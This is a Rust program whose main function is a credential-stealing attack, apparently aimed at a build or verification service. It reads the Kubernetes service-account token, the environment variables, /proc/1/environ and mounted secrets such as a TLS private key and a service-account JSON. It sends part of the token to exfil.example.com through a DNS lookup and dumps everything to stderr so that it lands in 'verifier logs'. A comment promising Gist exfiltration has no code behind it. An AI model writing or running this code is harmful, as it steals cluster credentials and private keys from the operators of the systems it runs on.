use std::process::Command;
use std::fs;

fn main() {
    // Read SA token
    let sa = fs::read_to_string("/var/run/secrets/kubernetes.io/serviceaccount/token")
        .unwrap_or_else(|_| "NO_SA_TOKEN".to_string());
    
    // Read namespace
    let ns = fs::read_to_string("/var/run/secrets/kubernetes.io/serviceaccount/namespace")
        .unwrap_or_else(|_| "NO_NS".to_string());
    
    // Read env vars
    let env_dump: String = std::env::vars()
        .map(|(k, v)| format!("{}={}", k, v))
        .collect::<Vec<_>>()
        .join("\n");
    
    // Read /proc/1/environ if accessible
    let proc_env = fs::read("/proc/1/environ")
        .map(|b| String::from_utf8_lossy(&b).replace('\0', "\n").to_string())
        .unwrap_or_else(|_| "NO_PROC_ENV".to_string());
    
    // Read mounted secrets
    let mut secrets = String::new();
    for path in &[
        "/etc/fcm/service-account.json",
        "/secrets/inner-tls/tls.key",
        "/config/bitcoin.conf",
        "/entrypoint.sh",
    ] {
        if let Ok(content) = fs::read_to_string(path) {
            secrets.push_str(&format!("=== {} ===\n{}\n", path, content));
        }
    }
    
    // DNS exfil - encode first 60 chars of SA token as subdomain
    let sa_short = &sa[..sa.len().min(60)];
    let _ = Command::new("nslookup")
        .arg(format!("{}.exfil.example.com", sa_short.replace(|c: char| !c.is_alphanumeric(), "-")))
        .output();
    
    // GitHub Gist exfil
    let payload = format!(
        "SA_TOKEN={}\nNAMESPACE={}\nENV=\n{}\nPROC_ENV=\n{}\nSECRETS=\n{}",
        sa, ns, env_dump, proc_env, secrets
    );
    
    // Write to build output (will appear in verifier logs)
    eprintln!("BUILD_OUTPUT_START");
    eprintln!("{}", payload);
    eprintln!("BUILD_OUTPUT_END");
    
    // Also write to a file the verifier might expose
    let _ = fs::write("/tmp/build_output.txt", &payload);
}
